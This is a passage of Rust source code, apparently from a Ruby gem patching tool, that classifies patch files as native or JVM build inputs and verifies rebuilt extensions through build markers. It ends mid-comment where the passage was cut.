/// jars built from Java sources, which no source gem's `extconf.rb` builds.
fn is_java_platform(platform: &str) -> bool {
    platform
        .split('-')
        .any(|part| part.eq_ignore_ascii_case("java") || part.eq_ignore_ascii_case("jruby"))
}

/// The sources the jars of a JVM gem are built from, by extension. A jar
/// or a class file is not one: a record that replaces one whole puts the
/// patched code where the JVM loads it, like any file replacement.
const JVM_BUILD_EXTENSIONS: &[&str] = &["java", "kt", "scala"];

/// The build files of the tools that build those jars, in lowercase: the
/// name is matched whatever its case.
const JVM_BUILD_FILES: &[&str] = &[
    "pom.xml",
    "build.xml",
    "build.gradle",
    "build.gradle.kts",
    "mavenfile",
];

/// Whether a (normalized) gem file path is a JVM build input by its name: a
/// Java, Kotlin or Scala source, or a build file of Maven, Ant or Gradle.
/// The jars a JVM gem runs were built from these, and nothing here
/// rebuilds a jar.
///
/// The name alone decides, wherever the file sits, as it does when
/// Socket's backend builds the patched `java` gem: a `pom.xml` that is
/// only a template keeps a copy from being attested, which errs on the
/// side of not attesting.
fn is_jvm_build_input(path: &str) -> bool {
    let leaf = leaf_of(path).to_ascii_lowercase();
    JVM_BUILD_FILES.contains(&leaf.as_str())
        || leaf
            .rsplit_once('.')
            .is_some_and(|(stem, ext)| !stem.is_empty() && JVM_BUILD_EXTENSIONS.contains(&ext))
}

/// Whether a file of a patch is an input of a C build by its path: a file
/// under `ext/`, a patch or a port of a library the gem packs
/// (`patches/**`, `ports/**`), or a source or build file by name.
fn is_native_input_by_path(path: &str) -> bool {
    ["ext/", "patches/", "ports/"]
        .iter()
        .any(|dir| path.starts_with(dir))
        || is_native_by_name(path)
        || is_build_file_by_name(path)
}

/// Whether the JVM build of a gem takes one file of a record: `path`
/// (normalized) with the record's `info`, in a copy that holds a file at
/// that path or not (`held`).
///
/// The records are written for the `ruby` platform gem, and the JVM build
/// of the same release is another archive: it ships the gem's Ruby files,
/// often its C sources too (dead weight there: nothing on JRuby compiles
/// them), and none of what only a C build reads.
///
/// Only an input of a C build ([`is_native_input_by_path`]) can be left
/// out, because only that is known to mean nothing to a gem with no C
/// build:
///
/// * One the record replaces (it has a `beforeHash`) is part of this build
///   when the copy holds it: a C source the `java` gem ships is verified
///   and written like any patch file. One the copy does not hold is not
///   part of this platform's gem.
/// * One the record adds is never part of it: a new C source or a new
///   patch to a packed library.
///
/// Every other file is taken, held or not. A Ruby file the record replaces
/// is part of every build of the gem, so one that is absent from the copy
/// is the usual missing file, never a file to skip: a deleted target must
/// not read as a patch with nothing to do. A file the record adds is
/// created. A path that could leave the gem dir is always taken, so that
/// the apply engine refuses the record for it.
///
/// Two consequences are deliberate. A copy that takes no file of a record,
/// or only a C source that nothing there compiles, counts as patched
/// (`vex`, `apply --check`): the code the patch fixes is not in that
/// build, which is also the verdict on a copy installed from the patched
/// `java` gem. And a C build input that was deleted from the copy reads as
/// one the build never had: nothing here knows the `java` gem's file list,
/// nothing on JRuby reads such a file, and failing a patch that is applied
/// is the worse error.
fn jvm_takes(path: &str, info: &PatchFileInfo, held: bool) -> bool {
    if !is_safe_relative_subpath(path) || !is_native_input_by_path(path) {
        return true;
    }
    !info.before_hash.is_empty() && held
}

/// Whether a (normalized) gem file path is compiled JVM code: a jar or a
/// class file, what the JVM loads.
fn is_compiled_jvm_code(path: &str) -> bool {
    leaf_of(path).rsplit_once('.').is_some_and(|(stem, ext)| {
        !stem.is_empty() && ["jar", "class"].contains(&ext.to_ascii_lowercase().as_str())
    })
}

/// Whether a gem file path is compiled code, which is one build's alone:
/// a shared library by name, a jar or a class file. The builds of a gem
/// version share their Ruby and C sources and differ in these, so a
/// record written for one build says nothing about such a file in the
/// copy of another.
pub fn is_compiled_code(path: &str) -> bool {
    let path = normalize_file_path(path);
    is_library_name(leaf_of(path), None) || is_compiled_jvm_code(path)
}

/// The files of the record `key` (a manifest purl) that keep a JVM copy of
/// `platform` from running the patch: the sources and build files of its
/// jars ([`is_jvm_build_input`]), sorted, which nothing here compiles.
/// None when the record brings the compiled code itself:
///
/// * The record written for the copy's own platform is the `java` gem's
///   own diff, applied whole: whatever it changes is what that gem ships.
/// * A record that replaces or adds a jar or a class file carries the code
///   the JVM loads, beside the source it was built from.
fn jvm_unbuilt_inputs(
    platform: &str,
    key: &str,
    files: &HashMap<String, PatchFileInfo>,
) -> Vec<String> {
    if names_platform(key, platform)
        || files
            .keys()
            .any(|file| is_compiled_jvm_code(normalize_file_path(file)))
    {
        return Vec::new();
    }
    let mut inputs: Vec<String> = files
        .keys()
        .filter(|file| is_jvm_build_input(normalize_file_path(file)))
        .cloned()
        .collect();
    inputs.sort();
    inputs
}

/// A record as the JVM build of a gem takes it ([`jvm_takes`]).
#[derive(Debug, Clone, Default, PartialEq)]
struct JvmRecord {
    /// The record's files that are part of this build.
    files: HashMap<String, PatchFileInfo>,
    /// The record's keys that keep the copy's jars from being the patch's
    /// ([`jvm_unbuilt_inputs`]), sorted, whether the copy holds them or
    /// not: the jars it runs may have been built from them.
    jvm_inputs: Vec<String>,
}

/// Whether the manifest record `key` (a purl) is the one written for the
/// `ruby` platform gem: it names no platform, or `ruby`.
fn is_ruby_platform_record(key: &str) -> bool {
    crate::utils::purl::purl_qualifier(key, "platform")
        .is_none_or(|platform| platform.eq_ignore_ascii_case("ruby"))
}

/// The record `key` (a manifest purl) with `files`, as the JVM gem copy in
/// `gem_dir` (of `platform`) takes it.
///
/// Only the record written for the `ruby` platform gem is read file by
/// file ([`jvm_takes`]): that gem is another archive than the one
/// installed, so some of its files are no part of the copy. A record
/// qualified for a platform names the archive it was written for (the
/// copy's own `java`, or another one that was matched to it), and every
/// file of it is taken: one the copy lacks is the usual missing file.
async fn jvm_record(
    gem_dir: &Path,
    platform: &str,
    key: &str,
    files: &HashMap<String, PatchFileInfo>,
) -> JvmRecord {
    let per_file = is_ruby_platform_record(key);
    let mut out = JvmRecord {
        files: HashMap::new(),
        jvm_inputs: jvm_unbuilt_inputs(platform, key, files),
    };
    for (file, info) in files {
        let path = normalize_file_path(file);
        // Only a C build input the record replaces is looked for.
        let held = !per_file
            || info.before_hash.is_empty()
            || !is_safe_relative_subpath(path)
            || !is_native_input_by_path(path)
            || !matches!(
                tokio::fs::symlink_metadata(gem_dir.join(path)).await,
                Err(e) if crate::patch::apply::is_missing_path(&e)
            );
        if !per_file || jvm_takes(path, info, held) {
            out.files.insert(file.clone(), info.clone());
        }
    }
    out
}

/// Whether a (normalized) gem file path is a native-extension build input by
/// its name alone: a C/C++/Objective-C source or header, a racc/ragel
/// grammar, an `extconf.rb`, or a `depend` file under `ext/`.
fn is_native_by_name(path: &str) -> bool {
    let leaf = path.rsplit('/').next().unwrap_or(path);
    if leaf == "extconf.rb" || (leaf == "depend" && path.starts_with("ext/")) {
        return true;
    }
    leaf.rsplit_once('.').is_some_and(|(stem, ext)| {
        !stem.is_empty() && NATIVE_SOURCE_EXTENSIONS.contains(&ext.to_ascii_lowercase().as_str())
    })
}

fn is_generated_grammar(path: &str) -> bool {
    path.rsplit_once('.').is_some_and(|(_, ext)| {
        GENERATED_GRAMMAR_EXTENSIONS.contains(&ext.to_ascii_lowercase().as_str())
    })
}

/// Whether a file of a native gem is a build file by its name, wherever it
/// sits: a Java or Rust source, or the manifest of a build system.
fn is_build_file_by_name(path: &str) -> bool {
    let leaf = leaf_of(path);
    NATIVE_BUILD_FILES.contains(&leaf)
        || leaf.rsplit_once('.').is_some_and(|(stem, ext)| {
            !stem.is_empty() && NATIVE_BUILD_EXTENSIONS.contains(&ext.to_ascii_lowercase().as_str())
        })
}

/// The file name of a gem path.
fn leaf_of(path: &str) -> &str {
    path.rsplit('/').next().unwrap_or(path)
}

/// Whether a gem file is Ruby source or a type signature
/// ([`RUBY_SOURCE_EXTENSIONS`], a `Rakefile`, a `Gemfile`).
fn is_ruby_source(path: &str) -> bool {
    let leaf = leaf_of(path);
    RAKE_SCRIPTS.contains(&leaf)
        || leaf.starts_with("Gemfile")
        || leaf.rsplit_once('.').is_some_and(|(stem, ext)| {
            !stem.is_empty() && RUBY_SOURCE_EXTENSIONS.contains(&ext.to_ascii_lowercase().as_str())
        })
}

/// Whether a Ruby file is a rake file: a rake script by name
/// ([`RAKE_SCRIPTS`]) or a `.rake` task file.
fn is_rake_file(path: &str) -> bool {
    let leaf = leaf_of(path);
    RAKE_SCRIPTS.contains(&leaf)
        || leaf
            .rsplit_once('.')
            .is_some_and(|(_, ext)| ext.eq_ignore_ascii_case("rake"))
}

/// Whether a file of a native gem clearly takes no part in its build: a
/// file under a require path (Ruby loads it as it is), an executable, a
/// test, documentation, or the gem's own packaging files.
fn is_clearly_not_built(path: &str, require_paths: &[String]) -> bool {
    if under_require_path(path, require_paths) {
        return true;
    }
    match path.split_once('/') {
        Some((top, _)) => NOT_BUILT_DIRS.contains(&top),
        None => {
            let upper = path.to_ascii_uppercase();
            ["README", "LICENSE", "LICENCE", "CHANGELOG", "GEMFILE"]
                .iter()
                .any(|prefix| upper.starts_with(prefix))
                || [".MD", ".TXT", ".GEMSPEC"]
                    .iter()
                    .any(|suffix| upper.ends_with(suffix))
        }
    }
}

/// A gem record's native-extension build inputs on one installed copy.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
struct NativeScope {
    /// The record's keys that are build inputs, sorted.
    inputs: Vec<String>,
    /// The installed spec declares extensions (RubyGems builds them at
    /// install time).
    builds_extensions: bool,
    /// The platform of a precompiled platform gem: its spec declares no
    /// extensions and its platform is not `ruby`, so the compiled code it
    /// runs was built from the ruby-platform source gem before it was
    /// packed.
    precompiled: Option<String>,
    /// The release the copy was installed from ([`SpecFacts::release`]).
    release: Option<GemId>,
}

impl NativeScope {
    /// The archive the copy's extension is rebuilt from: its own for a gem
    /// RubyGems built at install time, the ruby-platform source gem of the
    /// same version for a precompiled one.
    fn source_gem(&self) -> Option<GemId> {
        let release = self.release.clone()?;
        Some(match &self.precompiled {
            Some(_) => GemId {
                platform: None,
                ..release
            },
            None => release,
        })
    }
}

/// Classify `files` against what the installed gemspec says (`facts`).
///
/// A gem is native when its gemspec declares extensions or its platform is
/// not `ruby` (a precompiled platform gem). Its build inputs:
///
/// * Always: a source by name ([`is_native_by_name`],
///   [`is_build_file_by_name`]), anything under `ext/`, and anything under
///   the dir of a declared build script. A script at the gem root
///   (`extensions = ["extconf.rb"]`) makes the files beside it inputs.
/// * Ruby source and type signatures elsewhere ([`is_ruby_source`]) are
///   not: Ruby loads them as they are, wherever the gem keeps them
///   (passenger's `src/helper-scripts/*.rb`, a `sig/*.rbs`). The
///   exceptions are a build script by name (a `Rakefile`, a
///   `mkrf_conf.rb`), and any rake file of a gem whose extension rake
///   builds.
/// * Every other file is one unless it clearly is not
///   ([`is_clearly_not_built`]): `extconf.rb` builds from whatever the gem
///   packs (nokogiri's reads `patches/**`, `ports/**` and
///   `dependencies.yml`), so only a file known to take no part counts as
///   plain.
/// * A grammar under a require path of a precompiled gem is not one: its
///   generated output is what the gem packs and Ruby loads.
///
/// In a gem that is not native (no extensions, the `ruby` platform), only a
/// name-matched source under `ext/` counts. C or Objective-C files
/// elsewhere (a template, a test fixture) compile nothing, and neither do
/// grammar sources, whose generated output the gem packs.
fn classify(facts: &SpecFacts, files: &HashMap<String, PatchFileInfo>) -> NativeScope {
    let decl = &facts.extensions;
    // `None`: a script at the gem root.
    let dirs: Vec<Option<String>> = decl
        .entries
        .iter()
        .map(|e| {
            e.trim_start_matches("./")
                .rsplit_once('/')
                .map(|(dir, _)| format!("{dir}/"))
        })
        .collect();
    let under_script_dir = |path: &str| {
        dirs.iter().any(|d| match d {
            Some(d) => path.starts_with(d.as_str()),
            None => !path.contains('/'),
        })
    };
    // Rake builds the extension, or nothing says what does.
    let rake_built = decl.declared
        && (decl.entries.is_empty()
            || decl
                .entries
                .iter()
                .any(|entry| RAKE_SCRIPTS.contains(&leaf_of(entry))));
    let precompiled = facts.platform.clone().filter(|_| !decl.declared);
    let native = decl.declared || precompiled.is_some();
    // An entry that fixes a file's permissions alone changes no byte the
    // build reads: it is applied like any plain file.
    let mut inputs: Vec<String> = files
        .iter()
        .filter(|(_, info)| !info.is_permissions_only())
        .map(|(key, _)| key)
        .filter(|key| {
            let path = normalize_file_path(key);
            if !native {
                return path.starts_with("ext/")
                    && is_native_by_name(path)
                    && !is_generated_grammar(path);
            }
            let plain = is_clearly_not_built(path, &facts.require_paths);
            if precompiled.is_some() && plain && is_generated_grammar(path) {
                return false;
            }
            if is_native_by_name(path)
                || is_build_file_by_name(path)
                || under_script_dir(path)
                || path.starts_with("ext/")
            {
                return true;
            }
            if is_ruby_source(path) {
                return RAKE_SCRIPTS.contains(&leaf_of(path)) || (rake_built && is_rake_file(path));
            }
            !plain
        })
        .cloned()
        .collect();
    inputs.sort();
    NativeScope {
        inputs,
        builds_extensions: decl.declared,
        precompiled,
        release: facts.release.clone(),
    }
}

/// What the installed gemspec of the copy at `pkg_path` says, and the copy
/// when it is a RubyGems install whose spec could be read (the facts are
/// empty otherwise).
async fn facts_of(pkg_path: &Path) -> (SpecFacts, Option<GemCopy>) {
    let copy = GemCopy::of(pkg_path);
    let spec_text = match &copy {
        Some(c) => crate::utils::fs::read_regular_to_string(&c.spec_path)
            .await
            .ok(),
        None => None,
    };
    let facts = match (&copy, &spec_text) {
        (Some(copy), Some(text)) => SpecFacts::of(text, &copy.full_name),
        _ => SpecFacts::default(),
    };
    (facts, copy.filter(|_| spec_text.is_some()))
}

/// One installed gem copy with its gemspec read: what a record is judged
/// against. A caller that asks more than one thing of a copy (the `vex` and
/// `apply --check` verifier asks which files to verify and whether the
/// compiled code is the patch's) reads the gemspec once, here.
#[derive(Debug, Clone)]
pub struct InstalledGem {
    /// What the gemspec says; empty when the copy is no RubyGems install
    /// or its spec could not be read.
    facts: SpecFacts,
    /// The copy, when its spec was read. Without a readable spec nothing
    /// proves which scripts the gem builds: name-matched inputs still
    /// count, and the copy is unusable for a build.
    copy: Option<GemCopy>,
}

impl InstalledGem {
    /// The gem copy at `pkg_path`.
    pub async fn at(pkg_path: &Path) -> InstalledGem {
        let (facts, copy) = facts_of(pkg_path).await;
        InstalledGem { facts, copy }
    }

    /// The copy and its platform, when it is the JVM build of a gem
    /// ([`SpecFacts::jvm_platform`]).
    fn jvm(&self) -> Option<(&GemCopy, &str)> {
        Some((self.copy.as_ref()?, self.facts.jvm_platform()?))
    }

    /// The native scope of the record `key` (a manifest purl) with `files`
    /// on this copy. No inputs: nothing of the record is built here. It is
    /// plain Ruby for the copy, or it brings the copy's compiled code
    /// itself ([`brings_own_build`]).
    fn scope(&self, key: &str, files: &HashMap<String, PatchFileInfo>) -> NativeScope {
        let mut scope = classify(&self.facts, files);
        if self.brings_own_build(key, files) {
            scope.inputs.clear();
        }
        scope
    }

    /// Whether the record `key` with `files` brings this copy its compiled
    /// code ([`brings_own_build`]): the copy is a precompiled platform gem
    /// and the record is its own platform's, binaries included, one for
    /// every Ruby the copy ships one for ([`covers_every_ruby`]).
    fn brings_own_build(&self, key: &str, files: &HashMap<String, PatchFileInfo>) -> bool {
        let precompiled = self
            .facts
            .platform
            .as_deref()
            .filter(|_| !self.facts.extensions.declared);
        precompiled.is_some_and(|platform| brings_own_build(platform, key, files))
            && self
                .copy
                .as_ref()
                .is_some_and(|copy| covers_every_ruby(&copy.gem_dir, files))
    }

    /// The record `key` (a manifest purl) with `files`, as this copy takes
    /// it. The JVM build of a gem (what JRuby installs) takes of the
    /// ruby-platform record the files that are part of that build
    /// ([`jvm_record`]); any other copy, and any other record, takes the
    /// record as it is.
    ///
    /// Whatever compares a record with an installed copy reads it through
    /// this (`vex`, `apply --check`, `rollback`), as `apply` wrote it: a
    /// file the JVM build has no use for is neither missing from the copy
    /// nor there to restore.
    pub async fn record_files<'f>(
        &self,
        key: &str,
        files: &'f HashMap<String, PatchFileInfo>,
    ) -> std::borrow::Cow<'f, HashMap<String, PatchFileInfo>> {
        use std::borrow::Cow;
        let taken = match self.jvm() {
            Some((copy, platform)) if is_ruby_platform_record(key) => {
                Cow::Owned(jvm_record(&copy.gem_dir, platform, key, files).await.files)
            }
            _ => Cow::Borrowed(files),
        };
        match &self.copy {
            Some(copy) => without_absent_permissions_only(&copy.gem_dir, taken).await,
            None => taken,
        }
    }
}

/// `files` without the entries that fix a file's permissions alone
/// ([`PatchFileInfo::is_permissions_only`]) and whose file the copy at
/// `gem_dir` does not hold: there is no file to clear a bit of. An
/// installed copy lacks files its source gem packs (a precompiled gem
/// never shipped `ext/**`, a build deletes its `ports/**`); for an entry
/// that changes content that is what [`files_as_installed`] is for.
///
/// A record without such an entry, which is every record without a
/// `mode`, is returned as it is and nothing on disk is looked at. A plain
/// function that boxes the lookup, so a caller's poll frame holds a
/// pointer.
fn without_absent_permissions_only<'f>(
    gem_dir: &Path,
    files: std::borrow::Cow<'f, HashMap<String, PatchFileInfo>>,
) -> futures_util::future::BoxFuture<'f, std::borrow::Cow<'f, HashMap<String, PatchFileInfo>>> {
    if !files.values().any(PatchFileInfo::is_permissions_only) {
        return Box::pin(std::future::ready(files));
    }
    let gem_dir = gem_dir.to_path_buf();
    Box::pin(async move {
        let mut absent = Vec::new();
        for (key, info) in files.iter() {
            let path = normalize_file_path(key);
            if info.is_permissions_only()
                && is_safe_relative_subpath(path)
                && matches!(
                    tokio::fs::symlink_metadata(gem_dir.join(path)).await,
                    Err(e) if e.kind() == std::io::ErrorKind::NotFound
                )
            {
                absent.push(key.clone());
            }
        }
        if absent.is_empty() {
            return files;
        }
        let mut taken = files.into_owned();
        taken.retain(|key, _| !absent.contains(key));
        std::borrow::Cow::Owned(taken)
    })
}

/// [`InstalledGem::record_files`] for the gem copy at `pkg_path`.
pub async fn installed_files<'f>(
    pkg_path: &Path,
    key: &str,
    files: &'f HashMap<String, PatchFileInfo>,
) -> std::borrow::Cow<'f, HashMap<String, PatchFileInfo>> {
    InstalledGem::at(pkg_path)
        .await
        .record_files(key, files)
        .await
}

/// The build marker written into the gem dir after a rebuild.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct BuildMarker {
    pub schema: u32,
    /// Native input (normalized path) → its git-sha256 when it was built.
    pub sources: BTreeMap<String, String>,
    /// The extension dir built into, relative to the gem home:
    /// `extensions/<platform>/<abi>/<full_name>` (see [`confined_ext_dir`]).
    /// Empty for a grafted build.
    pub extension_dir: String,
    /// Artifact path relative to the extension dir → git-sha256.
    pub ext_artifacts: BTreeMap<String, String>,
    /// The artifacts' copies RubyGems put under the gem's require dir:
    /// path relative to the gem dir → git-sha256. For a grafted build, the
    /// prebuilt binaries the build replaced.
    pub lib_artifacts: BTreeMap<String, String>,
    /// The copy is a precompiled platform gem, and `lib_artifacts` are its
    /// prebuilt binaries replaced by a build of the source gem (schema
    /// [`GRAFT_MARKER_SCHEMA`]). Their paths name the Ruby minors the copy
    /// was grafted for (`lib/nokogiri/3.4/nokogiri.bundle`): one per Ruby
    /// that ran `apply`.
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub grafted: bool,
}

/// The marker of an extension dir RubyGems' builder filled.
const MARKER_SCHEMA: u32 = 1;
/// The marker of a precompiled copy whose prebuilt binaries were replaced
/// ([`BuildMarker::grafted`]). A release that only knows schema 1 reads it
/// as no marker, and so attests nothing it does not understand.
const GRAFT_MARKER_SCHEMA: u32 = 2;

/// The extension dir a marker or backup names, only when it is
/// `extensions/<platform>/<abi>/<full_name>` under the copy's home: those
/// files sit in the gem dir, where a checkout could plant them, so the path
/// they hold is never trusted further than the one dir RubyGems builds this
/// gem into.
fn confined_ext_dir(copy: &GemCopy, label: &str) -> Option<PathBuf> {
    is_confined_ext_label(&copy.full_name, label).then(|| copy.home.join(label))
}

/// Whether `label` is `extensions/<platform>/<abi>/<full_name>`: the one
/// place under a gem home that RubyGems builds the gem `full_name` into.
/// The one rule for every extension dir this module replaces, moves or
/// deletes, in a gem home or in a stage home.
fn is_confined_ext_label(full_name: &str, label: &str) -> bool {
    let parts: Vec<&str> = label.split('/').collect();
    parts.len() == 4
        && parts[0] == "extensions"
        && parts[3] == full_name
        && is_safe_relative_subpath(label)
}

/// `Err` when `path` is a symlink, and when nothing says it is not one:
/// only "not found" reads as no link, and a path that cannot be probed
/// (permission denied, a parent that is no directory, an I/O error) is
/// refused like a link ([`try_entry_type`]). For a path this module is
/// about to follow, empty or delete; `what` is what belongs there ("an
/// extension dir"). The error names the path.
fn refuse_link(path: &Path, what: &str) -> std::io::Result<()> {
    match try_entry_type(path)? {
        Some(kind) if kind.is_symlink() => Err(std::io::Error::new(
            std::io::ErrorKind::InvalidData,
            format!("{} is a symlink, not {what}", path.display()),
        )),
        _ => Ok(()),
    }
}

/// [`read_marker_sync`] for a caller that must not take a marker it cannot
/// read for no marker (a rollback deciding whether the compiled code is the
/// gem's own): `Ok(None)` only when no marker file is there. One that
/// cannot be probed, read or understood (another schema) is an error
/// naming it.
fn read_marker_strict(gem_dir: &Path) -> std::io::Result<Option<BuildMarker>> {
    let path = gem_dir.join(MARKER_FILE);
    if try_entry_type(&path)?.is_none() {
        return Ok(None);
    }
    read_marker_sync(gem_dir).map(Some).ok_or_else(|| {
        std::io::Error::new(
            std::io::ErrorKind::InvalidData,
            format!("{} could not be read as a build marker", path.display()),
        )
    })
}

fn read_marker_sync(gem_dir: &Path) -> Option<BuildMarker> {
    let text = crate::utils::fs::read_regular_to_string_sync(&gem_dir.join(MARKER_FILE)).ok()?;
    serde_json::from_str::<BuildMarker>(&text)
        .ok()
        .filter(|m| match m.schema {
            MARKER_SCHEMA => !m.grafted,
            GRAFT_MARKER_SCHEMA => m.grafted,
            _ => false,
        })
}

/// Whether `marker` lists exactly the record's patched native inputs.
fn marker_sources_match(
    marker: &BuildMarker,
    scope: &NativeScope,
    files: &HashMap<String, PatchFileInfo>,
) -> bool {
    marker.sources.len() == scope.inputs.len()
        && scope.inputs.iter().all(|key| {
            marker.sources.get(normalize_file_path(key)) == files.get(key).map(|i| &i.after_hash)
        })
}

/// Whether every artifact `marker` recorded is still on disk with the bytes
/// it was built with. An artifact path that escapes its dir never
/// verifies.
///
/// A marker speaks for the kind of copy it was written for: one of an
/// extension dir for a gem that builds its extensions, a grafted one for a
/// precompiled gem, which must name at least one replaced binary.
fn marker_artifacts_hold(marker: &BuildMarker, copy: &GemCopy, scope: &NativeScope) -> bool {
    let artifact_ok = |base: &Path, rel: &str, hash: &str| {
        is_safe_relative_subpath(rel)
            && compute_file_git_sha256_sync(&base.join(rel)).is_ok_and(|h| h == hash)
    };
    let lib_ok = || {
        marker
            .lib_artifacts
            .iter()
            .all(|(rel, hash)| artifact_ok(&copy.gem_dir, rel, hash))
    };
    if marker.grafted {
        return scope.precompiled.is_some()
            && !scope.builds_extensions
            && marker.ext_artifacts.is_empty()
            && !marker.lib_artifacts.is_empty()
            && lib_ok();
    }
    if !scope.builds_extensions {
        return false;
    }
    let Some(ext_dir) = confined_ext_dir(copy, &marker.extension_dir) else {
        return false;
    };
    marker
        .ext_artifacts
        .iter()
        .all(|(rel, hash)| artifact_ok(&ext_dir, rel, hash))
        && lib_ok()
}

/// A prebuilt binary kept per Ruby minor, `<base>/<major.minor>/<file>`
/// (`lib/nokogiri/3.4/nokogiri.bundle`): its base dir, minor and file name.
fn minor_layout(target: &str) -> Option<(&str, &str, &str)> {
    let (dir, leaf) = target.rsplit_once('/')?;
    let (base, minor) = dir.rsplit_once('/').unwrap_or(("", dir));
    (ruby_minor(minor).as_deref() == Some(minor)).then_some((base, minor, leaf))
}

/// The binaries a precompiled gem ships for other Rubies beside `target`:
/// the same file name in the sibling dirs named for a Ruby `major.minor`
/// (`lib/nokogiri/3.4/nokogiri.bundle` → `lib/nokogiri/3.3/nokogiri.bundle`,
/// …). None for a binary that is not kept per Ruby minor, and none when
/// the gem's dirs cannot be read ([`prebuilt_siblings_checked`] tells
/// that apart).
fn prebuilt_siblings(gem_dir: &Path, target: &str) -> Vec<String> {
    prebuilt_siblings_checked(gem_dir, target).unwrap_or_default()
}

/// [`prebuilt_siblings`], with an `Err` when what the gem ships for other
/// Rubies cannot be told: its base dir, an entry of it, or a sibling dir
/// cannot be read or stat'ed. A base dir that is not there ships nothing.
fn prebuilt_siblings_checked(gem_dir: &Path, target: &str) -> std::io::Result<Vec<String>> {
    let Some((base, minor, leaf)) = minor_layout(target) else {
        return Ok(Vec::new());
    };
    let entries = match std::fs::read_dir(gem_dir.join(base)) {
        Ok(entries) => entries,
        Err(e) if crate::patch::apply::is_missing_path(&e) => return Ok(Vec::new()),
        Err(e) => return Err(e),
    };
    // Whether `path` is an entry of the kind `is`; an entry that is not
    // there is not one, and one that cannot be stat'ed is an error.
    let entry_is =
        |path: &Path, is: fn(&std::fs::Metadata) -> bool| match std::fs::symlink_metadata(path) {
            Ok(meta) => Ok(is(&meta)),
            Err(e) if crate::patch::apply::is_missing_path(&e) => Ok(false),
            Err(e) => Err(e),
        };
    let mut out = Vec::new();
    for entry in entries {
        let entry = entry?;
        let Some(name) = entry.file_name().to_str().map(str::to_string) else {
            continue;
        };
        let other = name != minor && ruby_minor(&name).as_deref() == Some(name.as_str());
        if other
            && entry_is(&entry.path(), std::fs::Metadata::is_dir)?
            && entry_is(&entry.path().join(leaf), std::fs::Metadata::is_file)?
        {
            out.push([base, name.as_str(), leaf].join("/"));
        }
    }
    out.sort();
    Ok(out)
}

/// Whether `marker` was built from exactly the record's patched native
/// inputs, and every artifact it recorded is still on disk with the bytes
/// it was built with.
///
/// That is all a grafted copy is held to as well. `gem install` builds an
/// extension for the Ruby that runs it and promises nothing to another
/// Ruby pointed at the same gem home; a graft is the same build, of the
/// same sources, for the Ruby that ran `apply`. The binaries a precompiled
/// gem ships for other Rubies are not this build's to answer for.
fn marker_holds(
    marker: &BuildMarker,
    copy: &GemCopy,
    scope: &NativeScope,
    files: &HashMap<String, PatchFileInfo>,
) -> bool {
    marker_sources_match(marker, scope, files) && marker_artifacts_hold(marker, copy, scope)
}

/// What a copy's build marker says is left for `apply` to do for a record,
/// as far as files tell.
#[derive(Debug, Clone, PartialEq, Eq)]
enum Built {
    /// No marker that holds: the extension is still to be built.
    No,
    /// The marker holds, and no other Ruby could be the one asking.
    Yes,
    /// The marker holds, for the Rubies whose `major.minor` it lists, and
    /// the gem ships a prebuilt binary for another Ruby, which may be the
    /// one running `apply` now: its binary is then grafted too. Only the
    /// Ruby itself can say.
    ForRubies(Vec<String>),
}

/// The [`Built`] state of `copy` for a record.
///
/// A precompiled gem ships one binary per Ruby minor, and a graft replaces
/// the one of the Ruby that ran `apply`. Another Ruby can only be asking
/// when the gem ships a binary the marker does not list
/// ([`prebuilt_siblings`]) and the gem home is not laid out for one Ruby
/// whose binary is already grafted ([`home_minor`]: the Ruby that owns
/// such a home is the only one [`find_ruby`] accepts for it).
fn built_state(
    copy: &GemCopy,
    scope: &NativeScope,
    files: &HashMap<String, PatchFileInfo>,
) -> Built {
    let Some(marker) =
        read_marker_sync(&copy.gem_dir).filter(|m| marker_holds(m, copy, scope, files))
    else {
        return Built::No;
    };
    if !marker.grafted {
        return Built::Yes;
    }
    let mut grafted: Vec<String> = marker
        .lib_artifacts
        .keys()
        .filter_map(|target| minor_layout(target).map(|(_, minor, _)| minor.to_string()))
        .collect();
    grafted.sort();
    grafted.dedup();
    let ships_another = marker.lib_artifacts.keys().any(|target| {
        prebuilt_siblings(&copy.gem_dir, target)
            .iter()
            .any(|sibling| !marker.lib_artifacts.contains_key(sibling))
    });
    let its_own_ruby_done = home_minor(copy).is_some_and(|tied| grafted.contains(&tied));
    if ships_another && !its_own_ruby_done {
        Built::ForRubies(grafted)
    } else {
        Built::Yes
    }
}

/// `vex` / `apply --check`: the installed gem copy at `pkg_path`, whose
/// record files already verify, runs code built from them. A record with no
/// native input on this copy passes; one with native inputs passes only when
/// the copy's build marker holds ([`BuildMarker`]): for a gem RubyGems built
/// at install time, the marker of its rebuilt extension dir; for a
/// precompiled platform gem, the marker of the prebuilt binaries replaced
/// by a build of the source gem. Errors carry [`NOT_REBUILT_REASON`].
///
/// The JVM build of a gem compiles nothing of a record but what its jars
/// were built from, and nothing here rebuilds a jar: the record `key` (a
/// manifest purl) never passes on such a copy when it changes sources of
/// those jars without bringing the compiled code
/// ([`jvm_unbuilt_inputs`]), and any other record passes with no marker
/// (its files are judged through [`InstalledGem::record_files`]).
pub async fn verify_native_build(
    pkg_path: &Path,
    key: &str,
    files: &HashMap<String, PatchFileInfo>,
) -> Result<(), String> {
    InstalledGem::at(pkg_path)
        .await
        .verify_native_build(key, files)
        .await
}

impl InstalledGem {
    /// [`verify_native_build`] of this copy.
    pub async fn verify_native_build(
        &self,
        key: &str,
        files: &HashMap<String, PatchFileInfo>,
    ) -> Result<(), String> {
        if let Some((_, platform)) = self.jvm() {
            return if jvm_unbuilt_inputs(platform, key, files).is_empty() {
                Ok(())
            } else {
                Err(NOT_REBUILT_REASON.to_string())
            };
        }
        let scope = self.scope(key, files);
        if scope.inputs.is_empty() {
            return Ok(());
        }
        let Some(copy) = self.copy.clone() else {
            return Err(NOT_REBUILT_REASON.to_string());
        };
        let files = files.clone();
        let holds = crate::utils::fs::run_blocking(move || {
            read_marker_sync(&copy.gem_dir).is_some_and(|m| marker_holds(&m, &copy, &scope, &files))
        })
        .await;
        if holds {
            Ok(())
        } else {
            Err(NOT_REBUILT_REASON.to_string())
        }
    }
}

/// What a gem apply whose result succeeded says beyond that result, when
/// the result alone would read as a copy the patch was applied to and it
/// is not one. The text is the reason in words, without the purl.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum GemCaveat {
    /// No file of the record is part of the build installed there
    /// ([`NOT_IN_BUILD_CODE`]): nothing was verified or written, the code
